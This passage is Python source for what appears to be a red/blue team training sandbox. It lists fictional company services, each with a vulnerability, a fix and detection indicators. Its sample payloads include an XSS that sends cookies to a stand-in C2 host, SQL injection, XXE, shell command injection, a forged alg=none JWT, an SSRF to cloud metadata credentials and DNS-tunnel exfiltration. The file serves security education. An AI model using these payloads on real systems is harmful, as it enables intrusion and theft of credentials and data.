"""
Zoloto Enterprise Sandbox Engine — 15 Google-scale virtual domains with
Red Team (Attacker), Blue Team (Defender), and Normal User (Auto Red+Blue) modes.
"""

from datetime import datetime
import random
import threading

ATTACKER_IPS = [
    "185.220.101.42",
    "45.155.205.91",
    "91.240.118.172",
    "103.145.12.88",
    "198.51.100.77",
]

DOMAINS = [
    {
        "id": "search",
        "domain": "zoloto.com",
        "name": "Zoloto Search",
        "short": "Search",
        "icon": "🔍",
        "color": "#4285F4",
        "category": "Core Web Portal",
        "tagline": "Enterprise knowledge & web search across Zoloto",
        "port": 443,
        "service": "HTTPS / Search Frontend",
        "normal_data": {
            "placeholder": "Search Zoloto Mail, Drive, Cloud docs, or security guides...",
            "quick_links": ["Q4 Engineering Roadmap", "Zoloto Security Policy", "Onboarding Guide", "API Reference"],
            "sample_results": [
                {"title": "Zoloto Workspace Handbook", "url": "https://docs.zoloto.com/handbook", "snippet": "Company-wide engineering guidelines, zero-trust principles, and service directory."},
                {"title": "Zoloto Cloud Architecture Overview", "url": "https://cloud.zoloto.com/arch", "snippet": "Multi-region compute clusters, IAM policies, and private VPC routing."},
                {"title": "Zoloto Status & Telemetry", "url": "https://status.zoloto.com", "snippet": "Real-time uptime and incident feed across all 15 Zoloto services."},
            ],
        },
        "vuln": {
            "title": "Reflected Cross-Site Scripting (XSS)",
            "cwe": "CWE-79",
            "owasp": "A03:2021 Injection",
            "mitre": "T1059.007 — JavaScript",
            "severity": "HIGH",
            "endpoint": "/search?q=",
            "sample_payload": "<script>fetch('https://c2.evil/steal?c='+document.cookie)</script>",
            "why_reason": "User search query input is echoed back into the HTML search results banner without HTML entity encoding or a strict Content-Security-Policy.",
            "technique": "Crafted search URLs embed executable <script> tags; when a victim employee clicks the link, the browser executes attacker JavaScript in the zoloto.com origin.",
            "impact": "Session hijacking, DOM defacement, and pivoting into authenticated Zoloto SSO sessions.",
            "flag": "ZOLOTO{reflected_xss_search_q}",
        },
        "blue_action": {
            "label": "Enable HTML Encoding & Strict CSP",
            "patch_summary": "Applied contextual HTML output escaping on `?q=` and enforced `Content-Security-Policy: script-src 'self'`.",
            "siem_indicator": "WAF alert: `<script>` payload detected in GET /search?q= query parameter",
            "network_indicator": "WaveTrace HTTP inspection reveals unencoded script tag reflection in response body",
        },
    },
    {
        "id": "mail",
        "domain": "mail.zoloto.com",
        "name": "Zoloto Mail",
        "short": "Mail",
        "icon": "✉️",
        "color": "#EA4335",
        "category": "Communications",
        "tagline": "Corporate email & encrypted messaging",
        "port": 25,
        "service": "SMTP / Webmail",
        "normal_data": {
            "inbox": [
                {"from": "hr@zoloto.com", "subject": "Annual Security Awareness Reminder", "time": "09:10", "suspicious": False, "preview": "Please review updated phishing reporting steps before Friday."},
                {"from": "security-alerts@z0l0t0-login.com", "subject": "URGENT: Password Expires Today — Verify SSO", "time": "09:24", "suspicious": True, "preview": "Click immediately to keep your accounts.zoloto.com session active."},
                {"from": "devops@zoloto.com", "subject": "Release v4.12 Scheduled Maintenance", "time": "08:45", "suspicious": False, "preview": "Zero-downtime rollout planned for api.zoloto.com."},
            ],
        },
        "vuln": {
            "title": "Missing DMARC Enforcement (Spear-Phishing Spoof)",
            "cwe": "CWE-290",
            "owasp": "A07:2021 Identification & Auth Failures",
            "mitre": "T1566.002 — Spearphishing Link",
            "severity": "HIGH",
            "endpoint": "SMTP Port 25 / Inbox Delivery",
            "sample_payload": "MAIL FROM:<ceo@zoloto.com> (SPF SoftFail, DMARC p=none)",
            "why_reason": "Mail gateway has DMARC set to `p=none` (monitor-only) instead of `p=reject`, allowing spoofed external senders into employee inboxes.",
            "technique": "Attacker sends lookalike/spoofed emails impersonating IT security to harvest employee credentials or deliver malicious links.",
            "impact": "Employee credential compromise and initial access into internal corporate applications.",
            "flag": "ZOLOTO{dmarc_none_phishing_bypass}",
        },
        "blue_action": {
            "label": "Enforce DMARC p=reject & Quarantine Phish",
            "patch_summary": "Set DMARC policy to `p=reject`, enabled strict SPF/DKIM alignment, and quarantined lookalike phishing messages.",
            "siem_indicator": "Mail Gateway: External email failed SPF alignment from spoofed zoloto.com header",
            "network_indicator": "NPath port 25 audit flags permissive SMTP relay/policy without DMARC reject",
        },
    },
    {
        "id": "drive",
        "domain": "drive.zoloto.com",
        "name": "Zoloto Drive",
        "short": "Drive",
        "icon": "📁",
        "color": "#FBBC05",
        "category": "Cloud Storage",
        "tagline": "Team files, financial sheets, and shared folders",
        "port": 443,
        "service": "HTTPS / File Sharing API",
        "normal_data": {
            "files": [
                {"id": "file-101", "name": "Product_Launch_Deck.pdf", "owner": "maya@zoloto.com", "visibility": "Team Only", "sensitive": False},
                {"id": "file-102", "name": "Q4_Acquisition_Budget_CONFIDENTIAL.xlsx", "owner": "finance@zoloto.com", "visibility": "Anyone With Link (Bug)", "sensitive": True},
                {"id": "file-103", "name": "Design_System_Icons.zip", "owner": "ux@zoloto.com", "visibility": "Org Internal", "sensitive": False},
            ],
        },
        "vuln": {
            "title": "Insecure Direct Object Reference (IDOR)",
            "cwe": "CWE-639",
            "owasp": "A01:2021 Broken Access Control",
            "mitre": "T1530 — Data from Cloud Storage",
            "severity": "CRITICAL",
            "endpoint": "/api/files/download?id=file-102",
            "sample_payload": "GET /api/files/download?id=file-102 (sequential ID enumeration)",
            "why_reason": "The download API checks only whether a file ID exists, not whether the requesting user has permission to access that owner's folder.",
            "technique": "Attacker enumerates predictable `file-101`, `file-102`, `file-103` identifiers to download confidential documents across teams.",
            "impact": "Mass exfiltration of confidential financial spreadsheets and private M&A documents.",
            "flag": "ZOLOTO{idor_drive_file_102_leaked}",
        },
        "blue_action": {
            "label": "Enforce Object-Level ACL & Revoke Public Link",
            "patch_summary": "Added strict server-side ownership/ACL validation on file download and switched file-102 back to Finance-only.",
            "siem_indicator": "DLP Alert: Sequential file ID enumeration (`file-100..110`) from non-owner session",
            "network_indicator": "Rapid HTTP 200 GET bursts to `/api/files/download?id=*` observed",
        },
    },
    {
        "id": "cloud",
        "domain": "cloud.zoloto.com",
        "name": "Zoloto Cloud",
        "short": "Cloud",
        "icon": "☁️",
        "color": "#34A853",
        "category": "Infrastructure",
        "tagline": "Compute clusters, containers, and webhook fetchers",
        "port": 8080,
        "service": "Cloud Console / Webhook Proxy",
        "normal_data": {
            "instances": [
                {"name": "prod-web-01", "region": "asia-south1", "status": "Running", "cpu": "34%"},
                {"name": "ml-inference-02", "region": "us-central1", "status": "Running", "cpu": "61%"},
                {"name": "webhook-proxy", "region": "eu-west1", "status": "Running", "cpu": "18%"},
            ],
        },
        "vuln": {
            "title": "Server-Side Request Forgery (SSRF) to Metadata",
            "cwe": "CWE-918",
            "owasp": "A10:2021 SSRF",
            "mitre": "T1552.005 — Cloud Instance Metadata API",
            "severity": "CRITICAL",
            "endpoint": "/webhook/preview?url=",
            "sample_payload": "url=http://169.254.169.254/latest/meta-data/iam/security-credentials/",
            "why_reason": "The cloud webhook preview endpoint fetches any user-supplied URL server-side without blocking loopback or cloud link-local IP ranges.",
            "technique": "Attacker points the server fetcher at `169.254.169.254` to read the compute instance's temporary IAM role credentials.",
            "impact": "Full cloud account escalation—attacker uses stolen IAM tokens to access production storage buckets.",
            "flag": "ZOLOTO{ssrf_imds_iam_token_stolen}",
        },
        "blue_action": {
            "label": "Block Metadata IP & Require IMDSv2",
            "patch_summary": "Enforced private/link-local IP denylist on outbound fetchers and upgraded instance metadata to token-required IMDSv2.",
            "siem_indicator": "Cloud Guard: Outbound SSRF request targeting 169.254.169.254 from webhook-proxy",
            "network_indicator": "NPath port 8080 scan + anomalous internal HTTP metadata query detected",
        },
    },
    {
        "id": "accounts",
        "domain": "accounts.zoloto.com",
        "name": "Zoloto Accounts",
        "short": "Accounts",
        "icon": "🔐",
        "color": "#4285F4",
        "category": "Identity & SSO",
        "tagline": "Single Sign-On, MFA, and OAuth sessions",
        "port": 443,
        "service": "OAuth2 / JWT SSO",
        "normal_data": {
            "current_user": "alex.sharma@zoloto.com",
            "mfa": "Optional (SMS/Disabled for legacy)",
            "active_sessions": 2,
        },
        "vuln": {
            "title": "JWT Signature Bypass (Weak Secret / alg=none)",
            "cwe": "CWE-347",
            "owasp": "A02:2021 Cryptographic Failures",
            "mitre": "T1606.002 — Forge Web Credentials",
            "severity": "CRITICAL",
            "endpoint": "/oauth/verify",
            "sample_payload": "{\"alg\":\"none\",\"typ\":\"JWT\"}.{\"sub\":\"superadmin@zoloto.com\",\"role\":\"admin\"}.",
            "why_reason": "The SSO token verifier honors the JWT header's `alg` field directly and fails to reject unsigned `alg=none` tokens.",
            "technique": "Attacker modifies the JWT payload claim to `role: admin`, sets header `alg: none`, strips the signature, and replays the forged token.",
            "impact": "Complete authentication bypass—impersonation of any Zoloto employee or workspace super-admin.",
            "flag": "ZOLOTO{jwt_alg_none_admin_forged}",
        },
        "blue_action": {
            "label": "Enforce RS256 Allowlist & Rotate Keys",
            "patch_summary": "Pinned asymmetric RS256 verification server-side, rejected `alg=none`, rotated signing keys, and enforced FIDO2 MFA.",
            "siem_indicator": "IAM Anomaly: Unsigned JWT (`alg=none`) presented for superadmin@zoloto.com",
            "network_indicator": "Auth gateway logged invalid signature algorithm header on /oauth/verify",
        },
    },
    {
        "id": "docs",
        "domain": "docs.zoloto.com",
        "name": "Zoloto Docs",
        "short": "Docs",
        "icon": "📝",
        "color": "#4285F4",
        "category": "Productivity",
        "tagline": "Collaborative documents and XML/DOCX import",
        "port": 443,
        "service": "Document Importer",
        "normal_data": {
            "recent_docs": ["Architecture RFC #42", "Incident Response Playbook", "Q3 OKRs"],
        },
        "vuln": {
            "title": "XML External Entity (XXE) Injection",
            "cwe": "CWE-611",
            "owasp": "A05:2021 Security Misconfiguration",
            "mitre": "T1005 — Data from Local System",
            "severity": "HIGH",
            "endpoint": "/import/xml",
            "sample_payload": "<!DOCTYPE doc [<!ENTITY xxe SYSTEM \"file:///etc/passwd\">]><doc>&xxe;</doc>",
            "why_reason": "The document importer uses an XML parser with external entity and DTD resolution enabled by default.",
            "technique": "Attacker uploads a malicious XML/DOCX manifest declaring a `SYSTEM` file entity, causing the server to embed local file contents into the rendered doc.",
            "impact": "Arbitrary server-side file disclosure (`/etc/passwd`, app configs, private keys).",
            "flag": "ZOLOTO{xxe_local_file_disclosure}",
        },
        "blue_action": {
            "label": "Disable XML DTD & External Entities",
            "patch_summary": "Configured `defusedxml` / disabled DTD & external entity resolution in the document import pipeline.",
            "siem_indicator": "AppSec Alert: `<!DOCTYPE` / `SYSTEM file://` entity detected in /import/xml upload",
            "network_indicator": "Suspicious outbound or local file read triggered from docs parser worker",
        },
    },
    {
        "id": "pay",
        "domain": "pay.zoloto.com",
        "name": "Zoloto Pay",
        "short": "Pay",
        "icon": "💳",
        "color": "#34A853",
        "category": "Finance & Billing",
        "tagline": "Enterprise invoicing, vendor payouts, and ledger",
        "port": 3306,
        "service": "Payment Portal / MySQL Backend",
        "normal_data": {
            "invoices": [
                {"id": "1041", "vendor": "CloudFiber Inc.", "amount": "$4,200.00", "status": "Paid"},
                {"id": "1042", "vendor": "HardwareOps Ltd.", "amount": "$11,850.00", "status": "Pending"},
            ],
        },
        "vuln": {
            "title": "SQL Injection (SQLi) on Invoice Lookup",
            "cwe": "CWE-89",
            "owasp": "A03:2021 Injection",
            "mitre": "T1190 — Exploit Public-Facing Application",
            "severity": "CRITICAL",
            "endpoint": "/invoices?id=",
            "sample_payload": "1041' UNION SELECT username,password_hash,api_secret,4 FROM users-- -",
            "why_reason": "The invoice search builds raw SQL via string concatenation (`SELECT * FROM invoices WHERE id = '` + input + `'`) instead of parameterized statements.",
            "technique": "Attacker injects `UNION SELECT` SQL syntax into the invoice ID parameter to query sensitive user and payment tables.",
            "impact": "Full dump of vendor bank metadata, user password hashes, and billing records.",
            "flag": "ZOLOTO{sqli_pay_ledger_dumped}",
        },
        "blue_action": {
            "label": "Parameterize SQL Queries & Enable WAF Rule",
            "patch_summary": "Migrated invoice lookup to prepared parameterized queries and activated strict SQLi WAF filtering.",
            "siem_indicator": "DB / WAF Alert: `UNION SELECT` SQL injection signature on /invoices?id=",
            "network_indicator": "NPath flags exposed database port 3306 risk; WAF logs SQL payload bursts",
        },
    },
    {
        "id": "maps",
        "domain": "maps.zoloto.com",
        "name": "Zoloto Maps",
        "short": "Maps",
        "icon": "🗺️",
        "color": "#FBBC05",
        "category": "Location Services",
        "tagline": "Campus navigation & logistics tracking",
        "port": 443,
        "service": "Geolocation API",
        "normal_data": {
            "locations": ["Zoloto HQ — Building A", "R&D Campus — Building C", "Tier-4 Data Center (Restricted)"],
        },
        "vuln": {
            "title": "Unrestricted Geolocation API Key & Internal Asset Leak",
            "cwe": "CWE-200",
            "owasp": "A01:2021 Broken Access Control",
            "mitre": "T1591 — Gather Victim Org Information",
            "severity": "MEDIUM",
            "endpoint": "/api/v1/facilities?include_internal=true",
            "sample_payload": "GET /api/v1/facilities?include_internal=true (unrestricted API key)",
            "why_reason": "Client-side Maps API key lacks HTTP referrer restrictions and the facilities endpoint returns internal data-center security zones to unauthenticated callers.",
            "technique": "Attacker inspects frontend JS bundle, extracts the unrestricted key, and queries `include_internal=true` to map restricted facilities.",
            "impact": "Billing abuse on Maps quota plus physical/infrastructure reconnaissance exposure.",
            "flag": "ZOLOTO{maps_internal_dc_coords_exposed}",
        },
        "blue_action": {
            "label": "Scope API Key & Strip Internal Facilities",
            "patch_summary": "Locked Maps API key to `*.zoloto.com` referrers and removed internal data-center coordinates from public JSON.",
            "siem_indicator": "API Gateway: Unauthenticated query with `include_internal=true` from external IP",
            "network_indicator": "External client scraping `/api/v1/facilities` using browser-extracted API key",
        },
    },
    {
        "id": "meet",
        "domain": "meet.zoloto.com",
        "name": "Zoloto Meet",
        "short": "Meet",
        "icon": "📹",
        "color": "#34A853",
        "category": "Video Conferencing",
        "tagline": "HD team meetings & executive briefings",
        "port": 443,
        "service": "WebRTC Signaling",
        "normal_data": {
            "rooms": [
                {"id": "room-1001", "title": "Frontend Daily Standup", "lobby": "Open"},
                {"id": "room-1002", "title": "Board Security Briefing", "lobby": "No PIN (Bug)"},
            ],
        },
        "vuln": {
            "title": "Predictable Meeting IDs & Missing Lobby Lock",
            "cwe": "CWE-330",
            "owasp": "A04:2021 Insecure Design",
            "mitre": "T1199 — Trusted Relationship / Eavesdropping",
            "severity": "MEDIUM",
            "endpoint": "/join/room-1002",
            "sample_payload": "GET /join/room-1001 .. room-1010 (sequential room join)",
            "why_reason": "Meeting IDs increment sequentially (`room-1001`, `room-1002`) with no host waiting room or passcode.",
            "technique": "Attacker iterates sequential room IDs to silently join active confidential executive calls.",
            "impact": "Unauthorized eavesdropping on private executive strategy and security briefings.",
            "flag": "ZOLOTO{meet_predictable_room_hijack}",
        },
        "blue_action": {
            "label": "Enforce Random Room UUIDs & Host Lobby",
            "patch_summary": "Replaced sequential room IDs with 128-bit random codes and enforced mandatory host admission lobby.",
            "siem_indicator": "Meet Audit: Sequential room enumeration attempt detected against room-1000..1010",
            "network_indicator": "Multiple HTTP 404/200 probes to `/join/room-*` from unauthenticated source",
        },
    },
    {
        "id": "play",
        "domain": "play.zoloto.com",
        "name": "Zoloto Store",
        "short": "Store",
        "icon": "🧩",
        "color": "#4285F4",
        "category": "App Marketplace",
        "tagline": "Approved internal browser extensions & tools",
        "port": 443,
        "service": "Extension Registry",
        "normal_data": {
            "extensions": [
                {"name": "Zoloto Password Helper", "version": "2.1.0", "publisher": "Zoloto SecOps", "verified": True},
                {"name": "QuickTab Productivity", "version": "1.9.4-unverified", "publisher": "external-dev", "verified": False},
            ],
        },
        "vuln": {
            "title": "Unsigned Extension Supply-Chain Injection",
            "cwe": "CWE-494",
            "owasp": "A08:2021 Software & Data Integrity Failures",
            "mitre": "T1195.002 — Compromise Software Supply Chain",
            "severity": "HIGH",
            "endpoint": "/extensions/publish",
            "sample_payload": "POST /extensions/publish (unsigned manifest injecting keylogger hook)",
            "why_reason": "The internal extension store accepts package updates without verifying cryptographic publisher signatures.",
            "technique": "Attacker uploads a trojanized extension update under a popular tool name; employee browsers auto-update and run the payload.",
            "impact": "Widespread endpoint browser compromise across employees installing workspace extensions.",
            "flag": "ZOLOTO{unsigned_extension_supply_chain}",
        },
        "blue_action": {
            "label": "Require Signed Packages & Revoke Bad Build",
            "patch_summary": "Enabled mandatory cryptographic package signature checks and removed unverified extension v1.9.4.",
            "siem_indicator": "Store Integrity Alert: Unsigned extension archive uploaded to /extensions/publish",
            "network_indicator": "Unusual POST upload to internal extension registry from non-publisher IP",
        },
    },
    {
        "id": "dev",
        "domain": "dev.zoloto.com",
        "name": "Zoloto Code",
        "short": "Code",
        "icon": "💻",
        "color": "#EA4335",
        "category": "Developer Platform",
        "tagline": "Internal Git repositories and CI/CD pipelines",
        "port": 22,
        "service": "Git / CI Runner",
        "normal_data": {
            "repos": [
                {"name": "zoloto/web-frontend", "last_commit": "chore: update icons", "leaked_secret": False},
                {"name": "zoloto/billing-worker", "last_commit": "temp: add .env for staging debug", "leaked_secret": True},
            ],
        },
        "vuln": {
            "title": "Exposed Production Credentials in Git History",
            "cwe": "CWE-798",
            "owasp": "A07:2021 Auth Failures",
            "mitre": "T1552.001 — Credentials In Files",
            "severity": "CRITICAL",
            "endpoint": "/repos/billing-worker/raw/.env",
            "sample_payload": "GET /repos/billing-worker/raw/.env -> REDIS_PASS=none, API_MASTER_KEY=zk_live_991a...",
            "why_reason": "A developer committed `.env` directly into an internal repo accessible across all contractor accounts without secret scanning.",
            "technique": "Attacker browses public/internal-all repos or scrapes git commit diffs for `API_KEY`, `.env`, and private SSH keys.",
            "impact": "Direct lateral movement into billing workers, databases, and secrets storage.",
            "flag": "ZOLOTO{git_env_master_key_exposed}",
        },
        "blue_action": {
            "label": "Purge .env, Enable Secret Scanning & Rotate Keys",
            "patch_summary": "Removed `.env` from git history, rotated exposed `zk_live_*` key, and enabled pre-receive secret push protection.",
            "siem_indicator": "Secret Scanner: Live API key pattern (`zk_live_`) detected in repo commit",
            "network_indicator": "NPath port 22 SSH check + automated scraper fetching `/raw/.env`",
        },
    },
    {
        "id": "admin",
        "domain": "admin.zoloto.com",
        "name": "Zoloto Admin",
        "short": "Admin",
        "icon": "🛡️",
        "color": "#EA4335",
        "category": "IT Administration",
        "tagline": "Workspace policy & network diagnostic console",
        "port": 8443,
        "service": "HTTPS Admin / Diagnostic Ping",
        "normal_data": {
            "admins": ["secops@zoloto.com", "infra-lead@zoloto.com"],
            "diagnostic_tool": "ping -c 2 <internal-host>",
        },
        "vuln": {
            "title": "OS Command Injection (CWE-78) in Diagnostic Tool",
            "cwe": "CWE-78",
            "owasp": "A03:2021 Injection",
            "mitre": "T1059.004 — Unix Shell",
            "severity": "CRITICAL",
            "endpoint": "/diag/ping?host=",
            "sample_payload": "127.0.0.1; id && cat /etc/zoloto/admin_secret",
            "why_reason": "The admin diagnostic tool concatenates user input straight into `subprocess.run(cmd, shell=True)`—the exact bug class practiced in NETRA's Command Injection lab.",
            "technique": "Attacker injects shell metacharacters (`;`, `&&`, `|`) after an IP address to execute arbitrary OS commands on the admin server.",
            "impact": "Full Remote Code Execution (RCE) on the workspace administration host.",
            "flag": "ZOLOTO{admin_cwe78_rce_shell_true}",
        },
        "blue_action": {
            "label": "Remove shell=True & Enforce IP Validation",
            "patch_summary": "Replaced shell string concatenation with `subprocess.run(['ping', '-c', '2', validated_ip], shell=False)` and strict IP validation.",
            "siem_indicator": "EDR Alert: Unexpected `/bin/sh -c ping ...; id` child process spawned by admin console",
            "network_indicator": "NPath flags 8443 admin interface; shell metacharacters observed in HTTP GET",
        },
    },
    {
        "id": "api",
        "domain": "api.zoloto.com",
        "name": "Zoloto API",
        "short": "API",
        "icon": "⚡",
        "color": "#FBBC05",
        "category": "Developer Gateway",
        "tagline": "Public & partner REST/GraphQL endpoints",
        "port": 80,
        "service": "HTTP/REST API Gateway",
        "normal_data": {
            "endpoints": ["/v1/health", "/v1/public/catalog", "/v1/users/export (Unfiltered)"],
        },
        "vuln": {
            "title": "Broken Object Property Level Auth & Unencrypted HTTP",
            "cwe": "CWE-213",
            "owasp": "API3:2023 Excessive Data Exposure",
            "mitre": "T1213 — Data from Info Repositories",
            "severity": "HIGH",
            "endpoint": "/v1/users/export",
            "sample_payload": "GET http://api.zoloto.com/v1/users/export -> returns internal SSN/token fields",
            "why_reason": "The API endpoint serializes full database user records over unencrypted port 80 HTTP without stripping private fields or rate limiting.",
            "technique": "Attacker queries `/v1/users/export` or sniffs plaintext HTTP traffic to harvest sensitive employee attributes.",
            "impact": "PII exposure + plaintext credential/token interception on the wire.",
            "flag": "ZOLOTO{api_excessive_data_http_leak}",
        },
        "blue_action": {
            "label": "Force HTTPS, Filter DTO Fields & Rate Limit",
            "patch_summary": "Redirected port 80 to HTTPS TLS 1.3, applied strict response DTO filtering, and enforced API rate limiting.",
            "siem_indicator": "API Monitor: Bulk PII export response (>500 rows) over plaintext HTTP",
            "network_indicator": "WaveTrace detects cleartext HTTP traffic exposing JSON auth headers",
        },
    },
    {
        "id": "vault",
        "domain": "vault.zoloto.com",
        "name": "Zoloto Vault",
        "short": "Vault",
        "icon": "🗄️",
        "color": "#34A853",
        "category": "Secrets & Cache",
        "tagline": "Internal TLS keys & high-speed Redis session cache",
        "port": 6379,
        "service": "Redis / Secrets Cache",
        "normal_data": {
            "cached_namespaces": ["session_cache", "feature_flags", "tls_ocsp_cache"],
        },
        "vuln": {
            "title": "Unauthenticated Internal Redis Exposure (No Auth)",
            "cwe": "CWE-306",
            "owasp": "A07:2021 Auth Failures",
            "mitre": "T1078 — Valid Accounts / Cache Hijack",
            "severity": "CRITICAL",
            "endpoint": "TCP 6379 (KEYS * / SET)",
            "sample_payload": "redis-cli -h vault.zoloto.com -p 6379 -> KEYS * / GET master_hmac",
            "why_reason": "Internal Redis cache runs with `requirepass` empty and binds to network-reachable interfaces—the exact exposure practiced in NETRA's Redis lab.",
            "technique": "Attacker connects directly to TCP port 6379 without credentials, enumerates all keys via `SCAN`/`KEYS *`, or writes rogue session keys.",
            "impact": "Complete takeover of cached user sessions, signing secrets, and application state.",
            "flag": "ZOLOTO{vault_redis_6379_no_auth}",
        },
        "blue_action": {
            "label": "Enable Redis ACL Password & Bind Localhost",
            "patch_summary": "Set strong `requirepass` / Redis 7+ ACL rules, bound Redis to `127.0.0.1`, and blocked external port 6379.",
            "siem_indicator": "Network IDS: Unauthenticated `KEYS *` / `SCAN` command sent to port 6379",
            "network_indicator": "NPath flags CRITICAL port 6379 exposure; WaveTrace logs plaintext Redis commands",
        },
    },
    {
        "id": "status",
        "domain": "status.zoloto.com",
        "name": "Zoloto Status",
        "short": "Status",
        "icon": "📡",
        "color": "#4285F4",
        "category": "Observability & DNS",
        "tagline": "Global service availability & network telemetry",
        "port": 53,
        "service": "DNS / Health Beacons",
        "normal_data": {
            "uptime_30d": "99.98%",
            "dns_queries_min": 420,
        },
        "vuln": {
            "title": "DNS Tunneling Data Exfiltration (Covert Channel)",
            "cwe": "CWE-200",
            "owasp": "Network Exfiltration",
            "mitre": "T1071.004 — DNS Application Layer Protocol",
            "severity": "HIGH",
            "endpoint": "UDP 53 (*.exfil.bad-c2.example)",
            "sample_payload": "TXT query: 7a6f6c6f746f5f736563726574.exfil.bad-c2.example",
            "why_reason": "Egress DNS queries are permitted unconditionally without inspecting subdomain length, entropy, or unknown external authoritative domains.",
            "technique": "Compromised host hex-encodes sensitive data into 50+ char DNS subdomains (`<hex>.exfil.bad-c2.example`) to smuggle data past firewalls.",
            "impact": "Silent, long-term data exfiltration bypassing HTTP proxies and firewall blocks.",
            "flag": "ZOLOTO{dns_tunnel_exfil_channel}",
        },
        "blue_action": {
            "label": "Sinkhole C2 Domain & Enable DNS Anomaly Filter",
            "patch_summary": "Sinkholed `exfil.bad-c2.example`, blocked high-entropy long DNS queries (>40 chars), and isolated beaconing host.",
            "siem_indicator": "DNS Analytics: 48-char hex-encoded subdomain query burst to newly registered domain",
            "network_indicator": "WaveTrace DNS intelligence flags 40+ character tunneling queries on UDP 53",
        },
    },
]

DOMAIN_MAP = {d["id"]: d for d in DOMAINS}


class ZolotoSandbox:
    """Thread-safe virtual simulation state for the 15-domain Zoloto company."""

    def __init__(self):
        self._lock = threading.Lock()
        self.role = None  # None until user chooses 'red' | 'blue' | 'normal'
        self.guided = True
        self.auto_running = True
        self.tick_count = 0
        self.blocked_ips: list[str] = []
        self.events: list[dict] = []
        self.domains_state: dict[str, dict] = {}
        self._init_domain_states()

    def _init_domain_states(self):
        self.tick_count = 0
        self.blocked_ips = []
        self.events = []
        self.domains_state = {
            d["id"]: {
                "recon_done": False,
                "compromised": False,
                "patched": False,
                "under_attack": False,
                "inspected": False,
                "alerts": 0,
                "last_attacker_ip": None,
                "captured_flag": None,
            }
            for d in DOMAINS
        }

    def _log(self, actor: str, domain_id: str, action: str, severity: str, message: str, technique: str = "", source_ip: str = ""):
        domain_name = DOMAIN_MAP[domain_id]["domain"] if domain_id in DOMAIN_MAP else "zoloto.com"
        entry = {
            "id": len(self.events) + 1,
            "time": datetime.now().strftime("%H:%M:%S"),
            "actor": actor,  # RED | BLUE | USER | SYSTEM
            "domain_id": domain_id,
            "domain": domain_name,
            "action": action,
            "severity": severity,
            "message": message,
            "technique": technique,
            "source_ip": source_ip,
        }
        self.events.insert(0, entry)
        if len(self.events) > 80:
            self.events = self.events[:80]

    def set_role(self, role: str, guided: bool = True) -> dict:
        if role not in {"red", "blue", "normal"}:
            raise ValueError("Role must be 'red', 'blue', or 'normal'.")
        with self._lock:
            self.role = role
            self.guided = bool(guided)
            self.auto_running = True
            self._init_domain_states()
            mode_label = {
                "red": "Red Team (Manual Attacker vs Automated Blue Telemetry)",
                "blue": "Blue Team (Manual Defender vs Automated Red Attacks)",
                "normal": "Normal User (Automated Red & Blue Live Learning Observer)",
            }[role]
            self._log(
                "SYSTEM",
                "search",
                "Session Started",
                "INFO",
                f"Entered Zoloto Sandbox in {mode_label} mode.",
            )
            if role == "blue":
                # Seed an initial attack alert so Blue Team immediately has telemetry to defend!
                self._automated_red_step_locked(preferred_id="pay")
            elif role == "normal":
                self._automated_red_step_locked(preferred_id="drive")
            return self._snapshot_locked()

    def reset(self) -> dict:
        with self._lock:
            role = self.role or "normal"
            self._init_domain_states()
            self._log("SYSTEM", "search", "Environment Reset", "INFO", f"Sandbox reset in {role.upper()} mode.")
            if role == "blue":
                self._automated_red_step_locked(preferred_id="pay")
            elif role == "normal":
                self._automated_red_step_locked(preferred_id="drive")
            return self._snapshot_locked()

    def toggle_auto(self, enabled: bool) -> dict:
        with self._lock:
            self.auto_running = bool(enabled)
            return self._snapshot_locked()

    def _automated_red_step_locked(self, preferred_id: str | None = None):
        candidates = [
            d for d in DOMAINS
            if not self.domains_state[d["id"]]["patched"]
            and not self.domains_state[d["id"]]["compromised"]
        ]
        if not candidates:
            # All domains patched or already compromised — probe a random unpatched domain
            unpatched = [d for d in DOMAINS if not self.domains_state[d["id"]]["patched"]]
            if not unpatched:
                self._log("RED", "search", "Attack Wave Blocked", "LOW", "Automated Red Team found all 15 domains patched!")
                return
            candidates = unpatched

        target = DOMAIN_MAP[preferred_id] if preferred_id and preferred_id in DOMAIN_MAP else random.choice(candidates)
        st = self.domains_state[target["id"]]
        attacker_ip = random.choice(ATTACKER_IPS)

        if attacker_ip in self.blocked_ips:
            self._log(
                "BLUE",
                target["id"],
                "WAF Blocked Probe",
                "LOW",
                f"Blocked automated probe from {attacker_ip} against {target['domain']} (IP already on denylist).",
                technique=target["vuln"]["mitre"],
                source_ip=attacker_ip,
            )
            return

        st["under_attack"] = True
        st["alerts"] += 1
        st["last_attacker_ip"] = attacker_ip

        # Escalate to compromise if it's already been probed once or on initial breach
        if st["alerts"] >= 2 or preferred_id is not None:
            st["compromised"] = True
            self._log(
                "RED",
                target["id"],
                f"Exploited {target['vuln']['title']}",
                target["vuln"]["severity"],
                f"Automated Red Team exploited {target['domain']} ({target['vuln']['endpoint']}) from {attacker_ip}!",
                technique=f"{target['vuln']['cwe']} · {target['vuln']['mitre']}",
                source_ip=attacker_ip,
            )
        else:
            self._log(
                "RED",
                target["id"],
                f"Probing {target['domain']}",
                "MEDIUM",
                f"Automated Red Team probing {target['domain']} ({target['vuln']['endpoint']}) from {attacker_ip}.",
                technique=target["vuln"]["mitre"],
                source_ip=attacker_ip,
            )

    def _automated_blue_step_locked(self):
        compromised_or_attacked = [
            d for d in DOMAINS
            if self.domains_state[d["id"]]["compromised"] or self.domains_state[d["id"]]["under_attack"]
        ]
        if not compromised_or_attacked:
            return
        target = compromised_or_attacked[0]
        st = self.domains_state[target["id"]]
        ip = st.get("last_attacker_ip")
        if ip and ip not in self.blocked_ips:
            self.blocked_ips.append(ip)
        st["patched"] = True
        st["compromised"] = False
        st["under_attack"] = False
        st["inspected"] = True
        self._log(
            "BLUE",
            target["id"],
            target["blue_action"]["label"],
            "LOW",
            f"Automated Blue Team mitigated {target['domain']}: {target['blue_action']['patch_summary']}",
            technique=target["vuln"]["cwe"],
            source_ip=ip or "",
        )

    def tick(self) -> dict:
        with self._lock:
            if not self.role or not self.auto_running:
                return self._snapshot_locked()
            self.tick_count += 1
            if self.role == "blue":
                self._automated_red_step_locked()
            elif self.role == "normal":
                if self.tick_count % 2 == 1:
                    self._automated_red_step_locked()
                else:
                    self._automated_blue_step_locked()
            elif self.role == "red":
                # Blue Team passively generates telemetry alerts on compromised domains
                compromised = [d for d in DOMAINS if self.domains_state[d["id"]]["compromised"]]
                if compromised and self.tick_count % 3 == 0:
                    d = random.choice(compromised)
                    self.domains_state[d["id"]]["alerts"] += 1
                    self._log(
                        "BLUE",
                        d["id"],
                        "SIEM Anomaly Flagged",
                        "MEDIUM",
